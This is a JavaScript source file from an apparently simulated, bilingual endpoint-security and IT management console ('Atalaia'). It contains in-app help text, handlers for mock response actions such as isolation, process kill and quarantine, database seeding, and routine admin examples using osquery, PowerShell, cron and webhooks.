 {id:'gov',t:{pt:'Governança',en:'Governance'},b:{pt:['Ações e auditoria: tudo que muda algo fica registrado, inclusive tentativas bloqueadas. Não há botão para apagar.','Administração: o administrador global cria usuários e define os níveis de cada um.','Integrações: SIEM, ITSM, e-mail, webhook, chat, diretório, Zabbix e Grafana, todos simulados. A integração real com Zabbix e Grafana está no roadmap.'],en:['Actions & audit: everything that changes something is logged, including blocked attempts. There is no delete button.','Administration: the global administrator creates users and sets each one’s levels.','Integrations: SIEM, ITSM, email, webhook, chat, directory, Zabbix and Grafana, all simulated. The real Zabbix and Grafana integration is on the roadmap.']}},
 {id:'real',t:{pt:'Ambiente real',en:'Real environment'},b:{pt:['Cada tela tem o botão "Ambiente real" no topo, com as ferramentas e comandos que fariam aquilo de verdade (osquery, Fleet, Wazuh, Ansible, winget, Intune).','O kit de scripts reais fica no repositório, pasta scripts/, e simula por padrão.','O desenho de login com SSO e MFA está em docs/seguranca-e-acesso.md.'],en:['Each screen has the "Real environment" button at the top, with the tools and commands that would do it for real (osquery, Fleet, Wazuh, Ansible, winget, Intune).','The real script kit lives in the repository scripts/ folder and simulates by default.','The SSO and MFA sign-in design is in docs/seguranca-e-acesso.md.']}},
 {id:'honest',t:{pt:'Sem IA e sem dados reais',en:'No AI and no real data'},b:{pt:['Nenhum módulo usa inteligência artificial. "Perguntar" e o assistente do banco funcionam por regras.','Todos os nomes, máquinas, CVEs, alertas, arquivos e endereços são fictícios.','Permissões e auditoria rodam no navegador: servem para demonstrar o modelo, não para proteger dados reais.'],en:['No module uses artificial intelligence. "Ask" and the database assistant work by rules.','All names, machines, CVEs, alerts, files and addresses are fictitious.','Permissions and audit run in the browser: they demonstrate the model, they do not protect real data.']}},
 {id:'brand',t:{pt:'Usar com a marca da sua empresa',en:'Use it with your company brand'},b:{pt:['Pode trocar o nome Atalaia e o logo pelos da sua empresa, ajustar cores e textos e usar internamente ou com clientes.','O nome fica em APP.name e APP.short (arquivo src/part3.js); o logo é o símbolo SVG no topo de src/part1.html.','O que deve ficar: o arquivo LICENSE com o aviso de copyright de William Da Silva Santos (KaLeK), exigido pela licença MIT.','Condição do autor para usar com outra marca: a tela de login continua mostrando quem desenvolveu o sistema ("Desenvolvido por William Da Silva Santos (KaLeK)", de APP.author).','O passo a passo está em docs/personalizar-marca.md.'],en:['You may replace the Atalaia name and logo with your company’s, adjust colors and texts, and use it internally or with clients.','The name lives in APP.name and APP.short (src/part3.js); the logo is the SVG symbol at the top of src/part1.html.','What must stay: the LICENSE file with the copyright notice of William Da Silva Santos (KaLeK), required by the MIT license.','Author’s condition for using another brand: the sign-in screen keeps showing who built the system ("Built by William Da Silva Santos (KaLeK)", from APP.author).','Step by step in docs/personalizar-marca.md.']}},
 {id:'keys',t:{pt:'Atalhos',en:'Shortcuts'},b:{pt:['Esc fecha painéis e janelas.','Ctrl+Enter executa o SQL no console do banco.','O endereço muda com a tela (#threat, #reports…): dá para favoritar.'],en:['Esc closes panels and dialogs.','Ctrl+Enter runs SQL in the database console.','The address follows the screen (#threat, #reports…): you can bookmark it.']}}
];
VIEWS.docs=()=>{
 const q=(U.m.docQ||'').trim().toLowerCase(), norm=s=>s.toLowerCase().normalize('NFD').replace(/[\u0300-\u036f]/g,'');
 const hit=d=>!q||norm(L(d.t)+' '+L(d.b).join(' ')).includes(norm(q));
 const list=DOCS.filter(hit), cur=list.find(d=>d.id===U.m.doc)||list[0];
 return `<div class="docs"><div class="card docs-nav"><input class="input" id="doc-q" placeholder="${tt('Buscar na ajuda','Search help')}" value="${esc(U.m.docQ)}" autocomplete="off" aria-label="${tt('Buscar na ajuda','Search help')}">
 <div class="stack" style="gap:4px;margin-top:10px">${list.map(d=>`<button class="tl ${cur&&cur.id===d.id?'on':''}" data-act="doc" data-v="${d.id}"><span><b>${esc(L(d.t))}</b></span></button>`).join('')||`<div class="empty">${tt('Nada encontrado.','Nothing found.')}</div>`}</div></div>
 <div class="card docs-body">${cur?`<h3 style="margin:0">${esc(L(cur.t))}</h3><ul class="steps">${L(cur.b).map(s=>`<li>${esc(s)}</li>`).join('')}</ul>`:''}<p class="muted" style="margin:0">${tt('Documentação completa no repositório: README e pasta docs/.','Full documentation in the repository: README and the docs/ folder.')}</p></div></div>`;
};

/* ===================== AÇÕES DESTES MÓDULOS ===================== */
function mJob(type,ids,pt,en,extra){const j=createJob({type,ids,label:{pt,en}}); if(extra) Object.assign(j,extra); save(); return j;}
const _applyOkM=applyOk;
applyOk=function(j,id){
 const e=epById(id), m=S.mods;
 if(!m) return _applyOkM(j,id);
 switch(j.type){
  case 'isolate': if(e){e.isolated=true; m.alerts.forEach(a=>{if(a.ep===id&&(a.st==='new'||a.st==='inv')) a.st='cont';});} return;
  case 'release': if(e) e.isolated=false; return;
  case 'kill': {const a=m.alerts.find(x=>x.id===j.alert); if(a&&(a.st==='new'||a.st==='inv')) a.st='cont';} return;
  case 'fimrev': {const f=m.fim.find(x=>x.id===j.fim); if(f) f.st='rev';} return;
  case 'clean': if(e) e.free=Math.min(e.disk,e.free+Math.round(e.disk*.18)); return;
  case 'reboot': {const p=m.perf[id]; if(p){p.up=0; p.cpu=Math.max(3,Math.round(p.cpu*.45)); p.mem=Math.max(18,Math.round(p.mem*.6));} if(e) e.seen=Date.now();} return;
  case 'policy': {const p=m.pol[j.pol]; if(p) p.bad=p.bad.filter(x=>x!==id);} return;
  case 'quar': {const f=m.sens.find(x=>x.id===j.sd); if(f) f.st='quar';} return;
  case 'sdscan': if(e&&e.fam!=='linux'&&Math.random()<.12){m.sens.unshift(sdFinding(e,Math.random,Date.now(),++m.sdSeq));} return;
 }
 _applyOkM(j,id);
};
function mClick(a,b){
 const id=b.dataset.id, m=S&&S.mods;
 switch(a){
  case 'thf': U.m.thF=b.dataset.v; render(true); return true;
  case 'fimf': U.m.fimF=b.dataset.v; render(true); return true;
  case 'pfs': U.m.pfS=b.dataset.v; render(true); return true;
  case 'sdf': U.m.sdF=b.dataset.v; render(true); return true;
  case 'doc': U.m.doc=b.dataset.v; render(true); return true;
  case 'th-open': openAlert(id); return true;
  case 'th-st': {const al=M().alerts.find(x=>x.id===id); if(!al) return true; const o=al.st; al.st=b.dataset.v; mAudit('security','alert-status',`${al.id}: ${TH_ST[o].pt} → ${TH_ST[al.st].pt}`,`${al.id}: ${TH_ST[o].en} → ${TH_ST[al.st].en}`); toast(tt('Alerta atualizado: ','Alert updated: ')+L(TH_ST[al.st]),'ok'); save(); if(U.drawer==='alert') openAlert(id); render(true); return true;}
  case 'th-kill': {const al=M().alerts.find(x=>x.id===id), tp=TH_TPL[al.tpl]; openConfirm(tt('Encerrar processo','Kill process'),tt(`Encerrar ${tp.proc} (PID ${al.pid}) na máquina ${epById(al.ep).name}?`,`Kill ${tp.proc} (PID ${al.pid}) on ${epById(al.ep).name}?`),'',()=>{mJob('kill',[al.ep],`Encerrar processo ${tp.proc} · ${al.id}`,`Kill process ${tp.proc} · ${al.id}`,{alert:al.id}); closeAll(); render(true);},true); return true;}
  case 'th-iso': {const al=M().alerts.find(x=>x.id===id), e=epById(al.ep); openConfirm(tt('Isolar máquina','Isolate machine'),tt(`Isolar ${e.name}? Ela perde a rede, menos a conexão com o Atalaia, até ser liberada.`,`Isolate ${e.name}? It loses network access, except to Atalaia, until released.`),'',()=>{mJob('isolate',[e.id],`Isolar máquina ${e.name} · ${al.id}`,`Isolate machine ${e.name} · ${al.id}`); closeAll(); render(true);},true); return true;}
  case 'th-rel': {const al=M().alerts.find(x=>x.id===id), e=epById(al.ep); mJob('release',[e.id],`Liberar isolamento de ${e.name}`,`Release isolation of ${e.name}`); closeAll(); render(true); return true;}
  case 'fim-ok': {const f=M().fim.find(x=>x.id===id); f.st='ok'; mAudit('security','fim-baseline',`${f.id} aceita como linha de base: ${f.path}`,`${f.id} accepted as baseline: ${f.path}`); toast(tt('Mudança aceita como linha de base.','Change accepted as baseline.'),'ok'); save(); render(true); return true;}
  case 'fim-flag': {const mm=M(), f=mm.fim.find(x=>x.id===id); f.st='flag'; const e=epById(f.ep); mm.alerts.unshift({id:'AL-'+(++mm.alSeq),ts:Date.now(),ep:f.ep,tpl:e.fam==='linux'?8:e.fam==='mac'?11:2,st:'new',user:f.user,pid:1000+Math.floor(Math.random()*30000)});
   mAudit('security','fim-flag',`${f.id} marcada como suspeita e enviada para Ameaças (AL-${mm.alSeq})`,`${f.id} flagged as suspicious and sent to Threats (AL-${mm.alSeq})`); toast(tt('Enviada para Ameaças como alerta AL-','Sent to Threats as alert AL-')+mm.alSeq,'ok'); save(); render(true); return true;}
  case 'fim-rev': {const f=M().fim.find(x=>x.id===id); openConfirm(tt('Reverter alteração','Revert change'),tt(`Restaurar ${f.path} para a versão ${f.hb} na máquina ${epById(f.ep).name}?`,`Restore ${f.path} to version ${f.hb} on ${epById(f.ep).name}?`),'',()=>{mJob('fimrev',[f.ep],`Reverter ${f.id}`,`Revert ${f.id}`,{fim:f.id}); closeAll(); render(true);},true); return true;}
  case 'pf-clean': {const e=epById(id); mJob('clean',[id],`Limpar disco de ${e.name} (temporários e cache de atualização)`,`Clean disk on ${e.name} (temp files and update cache)`); render(true); return true;}
  case 'pf-reboot': {const e=epById(id); openConfirm(tt('Reiniciar máquina','Restart machine'),tt(`Reiniciar ${e.name}? O usuário recebe aviso de 5 minutos.`,`Restart ${e.name}? The user gets a 5-minute warning.`),'',()=>{mJob('reboot',[id],`Reiniciar ${e.name}`,`Restart ${e.name}`); closeAll(); render(true);}); return true;}
  case 'pol-open': openPolicy(id); return true;
  case 'pol-enf': {const p=POLS.find(x=>x.id===id), bad=polBad(p); if(!bad.length) return true; openConfirm(tt('Aplicar política','Apply policy'),tt(`Aplicar "${p.n.pt}" nas ${bad.length} máquinas fora dela?`,`Apply "${p.n.en}" to the ${bad.length} non-compliant machines?`),'',()=>{mJob('policy',bad,`Aplicar política ${p.id} · ${p.n.pt}`,`Apply policy ${p.id} · ${p.n.en}`,{pol:p.id}); closeAll(); render(true);}); return true;}
  case 'pol-save': {const p=POLS.find(x=>x.id===id), st=M().pol[id], v=($('#pol-grp')||{}).value; if(!v||v===st.grp) return true; const o=st.grp; st.grp=v; st.ver++; mAudit('config','policy-group',`${p.id}: grupo ${o} → ${v} (v${st.ver})`,`${p.id}: group ${o} → ${v} (v${st.ver})`); toast(tt('Grupo da política salvo.','Policy group saved.'),'ok'); save(); openPolicy(id); render(true); return true;}
  case 'pol-tog': {const p=POLS.find(x=>x.id===id), st=M().pol[id]; st.on=!st.on; st.ver++; mAudit('config','policy-toggle',`${p.id} ${st.on?'ativada':'desativada'}`,`${p.id} ${st.on?'enabled':'disabled'}`); save(); openPolicy(id); render(true); return true;}
  case 'sd-quar': {const f=M().sens.find(x=>x.id===id); openConfirm(tt('Mover para quarentena','Move to quarantine'),tt(`Mover ${f.path} para a pasta protegida da máquina ${epById(f.ep).name}? O dono do arquivo é avisado.`,`Move ${f.path} to the protected folder on ${epById(f.ep).name}? The file owner is notified.`),'',()=>{mJob('quar',[f.ep],`Quarentena ${f.id}`,`Quarantine ${f.id}`,{sd:f.id}); closeAll(); render(true);}); return true;}
  case 'sd-acc': {const f=M().sens.find(x=>x.id===id); openConfirm(tt('Aceitar risco','Accept risk'),tt('O arquivo continua onde está e sai da lista de pendências. A decisão fica na auditoria.','The file stays where it is and leaves the pending list. The decision is logged.'),'',()=>{f.st='acc'; mAudit('security','sd-accept',`${f.id} risco aceito: ${f.path}`,`${f.id} risk accepted: ${f.path}`); save(); closeAll(); render(true);},true,'ACEITO'); return true;}
  case 'sd-scan': {const ids=S.eps.filter(e=>e.fam!=='linux'&&e.kind!=='pdv').map(e=>e.id); openConfirm(tt('Nova varredura','New scan'),tt(`Procurar dados sensíveis em ${ids.length} máquinas Windows e macOS (PDVs Linux ficam fora)?`,`Scan ${ids.length} Windows and macOS machines for sensitive data (Linux POS excluded)?`),'',()=>{mJob('sdscan',ids,'Varredura de dados sensíveis','Sensitive data scan'); closeAll(); render(true);}); return true;}
  case 'rp-run': openReport(id); return true;
  case 'rp-csv': reportCSV(id); return true;
  case 'rp-sql': {const r=repById(id); U.db.sql=r.sql; U.db.tab='sql'; U.db.res=null; if(!viewAllowed('db')){toast(t('rb_deny'),'bad'); return true;} closeAll(); U.view='db'; try{location.hash='db';}catch(e){} render(); return true;}
  case 'rp-add': {const rep=$('#rp-rep').value, f=$('#rp-f').value, to=($('#rp-to').value||'').trim(); if(!/^[^@\s]+@[^@\s]+\.[a-z]{2,}$/i.test(to)){toast(tt('E-mail inválido.','Invalid email.'),'bad'); return true;}
   const mm=M(); mm.sched.push({id:mm.schedSeq++,rep,f,to,next:Date.now()+(f==='d'?864e5:f==='w'?7*864e5:30*864e5)}); mAudit('config','report-schedule',`Envio agendado: ${repById(rep).t.pt} · ${FREQ[f].pt} · ${to}`,`Delivery scheduled: ${repById(rep).t.en} · ${FREQ[f].en} · ${to}`); toast(tt('Envio agendado (simulado).','Delivery scheduled (simulated).'),'ok'); save(); render(true); return true;}
  case 'rp-del': {const mm=M(), s=mm.sched.find(x=>x.id===+id); if(!s) return true; mm.sched=mm.sched.filter(x=>x!==s); mAudit('config','report-unschedule',`Envio removido: ${repById(s.rep).t.pt} · ${s.to}`,`Delivery removed: ${repById(s.rep).t.en} · ${s.to}`); save(); render(true); return true;}
  case 'in-test': integTest(id); return true;
  case 'in-cfg': openInteg(id); return true;
  case 'in-tog': {const x=INTEG.find(i=>i.id===id), st=M().integ[id]; st.on=!st.on; if(st.on&&st.st==='off') st.st='ok'; mAudit('config','integ-toggle',`${x.n.pt} ${st.on?'ativada':'desativada'}`,`${x.n.en} ${st.on?'enabled':'disabled'}`); save(); render(true); return true;}
  case 'in-save': {const x=INTEG.find(i=>i.id===id), st=M().integ[id], v=($('#in-dest')||{}).value||''; if(!/(\.atalaia\.demo|\.example)(:\d+)?([\/\s(]|$)/i.test(v)){toast(tt('Use um endereço .atalaia.demo ou .example (simulação).','Use an .atalaia.demo or .example address (simulation).'),'bad'); return true;} const o=st.dest||x.dest; st.dest=v.trim(); mAudit('config','integ-save',`${x.n.pt}: destino ${o} → ${st.dest}`,`${x.n.en}: destination ${o} → ${st.dest}`); toast(tt('Integração salva.','Integration saved.'),'ok'); save(); openInteg(id); render(true); return true;}
 }
 return false;
}
document.addEventListener('input',ev=>{if(ev.target.id==='doc-q'){U.m.docQ=ev.target.value; clearTimeout(window._dq); window._dq=setTimeout(()=>{render(true); const i=$('#doc-q'); if(i){i.focus(); i.setSelectionRange(i.value.length,i.value.length);}},200);}});

/* ---------- tabelas no banco ---------- */
function dbSeedMods(db){
 const m=M(), iso=ts=>new Date(ts).toISOString().slice(0,19).replace('T',' ');
 db.exec(`
 CREATE TABLE IF NOT EXISTS alertas(id TEXT PRIMARY KEY, data_hora TEXT, maquina_id TEXT REFERENCES maquinas(id), severidade TEXT, tatica TEXT, tecnica TEXT, titulo TEXT, processo TEXT, processo_pai TEXT, usuario TEXT, status TEXT);
 CREATE TABLE IF NOT EXISTS integridade_eventos(id TEXT PRIMARY KEY, data_hora TEXT, maquina_id TEXT REFERENCES maquinas(id), caminho TEXT, tipo TEXT, processo TEXT, usuario TEXT, hash_antes TEXT, hash_depois TEXT, status TEXT);
 CREATE TABLE IF NOT EXISTS desempenho(maquina_id TEXT PRIMARY KEY REFERENCES maquinas(id), cpu_pct INTEGER, memoria_pct INTEGER, disco_pct INTEGER, boot_seg INTEGER, ligada_ha_dias INTEGER, processo_top TEXT);
 CREATE TABLE IF NOT EXISTS politicas(id TEXT PRIMARY KEY, nome TEXT, categoria TEXT, plataforma TEXT, grupo TEXT, ativa INTEGER, versao INTEGER);
 CREATE TABLE IF NOT EXISTS politicas_nao_conformes(politica_id TEXT REFERENCES politicas(id), maquina_id TEXT REFERENCES maquinas(id), PRIMARY KEY(politica_id, maquina_id));
 CREATE TABLE IF NOT EXISTS dados_sensiveis(id TEXT PRIMARY KEY, data_hora TEXT, maquina_id TEXT REFERENCES maquinas(id), caminho TEXT, tipo TEXT, ocorrencias INTEGER, amostra_mascarada TEXT, status TEXT);
 CREATE TABLE IF NOT EXISTS relatorios_agendados(id INTEGER PRIMARY KEY, relatorio TEXT, frequencia TEXT, destinatarios TEXT, proxima_execucao TEXT);
 CREATE TABLE IF NOT EXISTS integracoes(id TEXT PRIMARY KEY, nome TEXT, tipo TEXT, ativa INTEGER, status TEXT, destino TEXT);`);
 const ins=(sql,rows)=>{const st=db.prepare(sql); rows.forEach(x=>st.run(x)); st.free();};
 db.exec('BEGIN');
 ins('INSERT OR REPLACE INTO alertas VALUES (?,?,?,?,?,?,?,?,?,?,?)',m.alerts.map(a=>{const tp=TH_TPL[a.tpl]; return [a.id,iso(a.ts),a.ep,tp.sev,tp.tac,tp.tid,tp.t.pt,tp.proc,tp.par,a.user,TH_ST[a.st].pt];}));
 ins('INSERT OR REPLACE INTO integridade_eventos VALUES (?,?,?,?,?,?,?,?,?,?)',m.fim.map(f=>[f.id,iso(f.ts),f.ep,f.path,FIM_KIND[f.kind].pt,f.proc,f.user,f.hb,f.kind==='del'?null:f.ha,FIM_ST[f.st].pt]));
 ins('INSERT OR REPLACE INTO desempenho VALUES (?,?,?,?,?,?,?)',S.eps.map(e=>{const p=perfOf(e); return [e.id,p.cpu,p.mem,p.disk,p.boot,p.up,p.proc];}));
 ins('INSERT OR REPLACE INTO politicas VALUES (?,?,?,?,?,?,?)',POLS.map(p=>{const st=m.pol[p.id]; return [p.id,p.n.pt,POL_CAT[p.cat].pt,PLAT_TXT[p.plat].pt,st.grp,st.on?1:0,st.ver];}));
 ins('INSERT OR REPLACE INTO politicas_nao_conformes VALUES (?,?)',POLS.flatMap(p=>polBad(p).map(id=>[p.id,id])));
 ins('INSERT OR REPLACE INTO dados_sensiveis VALUES (?,?,?,?,?,?,?,?)',m.sens.map(x=>[x.id,iso(x.ts),x.ep,x.path,SD_TYPES[x.typ].pt,x.cnt,x.sample,SD_ST[x.st].pt]));
 ins('INSERT OR REPLACE INTO relatorios_agendados VALUES (?,?,?,?,?)',m.sched.map(s=>[s.id,repById(s.rep).t.pt,FREQ[s.f].pt,s.to,iso(s.next)]));
 ins('INSERT OR REPLACE INTO integracoes VALUES (?,?,?,?,?,?)',INTEG.map(x=>{const st=m.integ[x.id]; return [x.id,x.n.pt,x.kind,st.on?1:0,IST[st.on?st.st:'off'].pt,st.dest||x.dest];}));
 db.exec('COMMIT');
}

/* ---------- guia "Ambiente real" destes módulos ---------- */
function regRealEnvM(){Object.assign(REAL_ENV,{
 threat:{pt:['Coleta de eventos: Sysmon no Windows, auditd no Linux e Endpoint Security no macOS, enviados ao Wazuh (open source) ou ao EDR da empresa.','Regras de detecção em formato Sigma, mapeadas para táticas e técnicas do MITRE ATT&CK.','Isolar máquina e encerrar processo são respostas ativas do EDR ou do Wazuh (active response), sempre com aprovação.'],en:['Event collection: Sysmon on Windows, auditd on Linux and Endpoint Security on macOS, shipped to Wazuh (open source) or the company EDR.','Detection rules in Sigma format, mapped to MITRE ATT&CK tactics and techniques.','Isolating a machine and killing a process are EDR or Wazuh active responses, always with approval.'],code:'# Linux: matar processo pelo PID (exemplo)\nsudo kill -9 <PID>\n\n# Windows (PowerShell, como administrador)\nStop-Process -Id <PID> -Force',where:'TH_TPL, openAlert()'},
 integrity:{pt:['Wazuh syscheck ou osquery (tabelas file_events e registry) monitoram os caminhos das regras.','A linha de base é o hash SHA-256 de cada arquivo; mudanças geram evento com processo e usuário.','Reverter exige backup ou gestão de configuração (Ansible, GPO) com a versão aprovada.'],en:['Wazuh syscheck or osquery (file_events and registry tables) watch the rule paths.','The baseline is each file’s SHA-256 hash; changes create an event with process and user.','Reverting needs a backup or configuration management (Ansible, GPO) holding the approved version.'],code:"-- osquery: mudanças recentes em /etc\nSELECT target_path, action, time\nFROM file_events\nWHERE target_path LIKE '/etc/%';",where:'FIM_RULES'},
 performance:{pt:['osquery (processes, system_info) para retratos sob demanda.','Prometheus com node_exporter (Linux) e windows_exporter (Windows) para séries no tempo.','Limpar disco e reiniciar viram scripts disparados pelo executor de ações.'],en:['osquery (processes, system_info) for on-demand snapshots.','Prometheus with node_exporter (Linux) and windows_exporter (Windows) for time series.','Clean disk and restart become scripts run by the action executor.'],code:"-- osquery: 5 processos que mais usam memória\nSELECT name, pid, resident_size/1048576 AS mb\nFROM processes ORDER BY resident_size DESC LIMIT 5;",where:'perfOf(), modsGen()'},
 policies:{pt:['Windows: Intune (perfis de configuração) ou GPO.','Linux: Ansible aplicando o estado desejado; macOS: perfis do MDM.','Conformidade: políticas osquery no Fleet (consulta que retorna linha = conforme).'],en:['Windows: Intune (configuration profiles) or GPO.','Linux: Ansible enforcing desired state; macOS: MDM profiles.','Compliance: osquery policies in Fleet (query returns a row = compliant).'],code:"-- Política: BitLocker ligado no C:\nSELECT 1 FROM bitlocker_info\nWHERE drive_letter = 'C:' AND protection_status = 1;",where:'POLS'},
 sensitive:{pt:['Varredura por expressões regulares em pastas de usuário e compartilhamentos, com validação (dígito do CPF, teste de Luhn).','Guarde só tipo, quantidade e caminho; nunca o dado encontrado.','Em Microsoft 365, o equivalente é a prevenção contra perda de dados (DLP) do Purview.'],en:['Regex scanning of user folders and shares, with validation (CPF check digit, Luhn test).','Store only type, count and path; never the data found.','In Microsoft 365, the equivalent is Purview data loss prevention (DLP).'],code:"# PowerShell: conta linhas com padrão de CPF (sem mostrar o valor)\n(Select-String -Path C:\\Users\\*\\Documents\\*.csv -Pattern '\\d{3}\\.\\d{3}\\.\\d{3}-\\d{2}').Count",where:'SD_TYPES, sdFinding()'},
 reports:{pt:['Os relatórios viram consultas SQL no banco central (PostgreSQL ou SQL Server).','Agendamento por cron ou Agendador de Tarefas, enviando pela integração de e-mail.','O botão SQL de cada relatório mostra a consulta equivalente.'],en:['Reports become SQL queries on the central database (PostgreSQL or SQL Server).','Scheduling via cron or Task Scheduler, delivered through the email integration.','Each report’s SQL button shows the equivalent query.'],code:'# cron: relatório semanal às 7h de segunda\n0 7 * * 1 /opt/atalaia/relatorio.sh patch infra@empresa.com.br',where:'REPORTS'},
 integrations:{pt:['SIEM: Syslog sobre TLS no formato CEF ou JSON.','ITSM: API REST do sistema de chamados com token de serviço.','Webhook e chat: HTTP POST com JSON assinado (HMAC).','Zabbix: itens do tipo trapper recebendo valores pelo zabbix_sender (porta 10051), ou item HTTP agent lendo um JSON do servidor.','Grafana: o servidor publica /metrics no formato Prometheus; o Prometheus coleta e o Grafana monta o painel.','Credenciais sempre em cofre, nunca no código.'],en:['SIEM: Syslog over TLS in CEF or JSON format.','ITSM: the ticketing system REST API with a service token.','Webhook and chat: HTTP POST with signed JSON (HMAC).','Zabbix: trapper items receiving values from zabbix_sender (port 10051), or an HTTP agent item reading JSON from the server.','Grafana: the server publishes /metrics in Prometheus format; Prometheus scrapes it and Grafana builds the dashboard.','Credentials always in a vault, never in code.'],code:"curl -X POST https://hooks.empresa.com.br/atalaia \\\n  -H 'Content-Type: application/json' \\\n  -d '{\"evento\":\"alerta\",\"severidade\":\"high\"}'",where:'INTEG'},
 docs:{pt:['A documentação completa fica no repositório (README e docs/).','Esta tela é a ajuda rápida dentro do sistema.'],en:['Full documentation lives in the repository (README and docs/).','This screen is the quick in-app help.'],code:'docs/\n  arquitetura.md\n  banco-de-dados.md\n  perfis-e-permissoes.md\n  seguranca-e-acesso.md\n  roadmap.md',where:'DOCS'}
});}
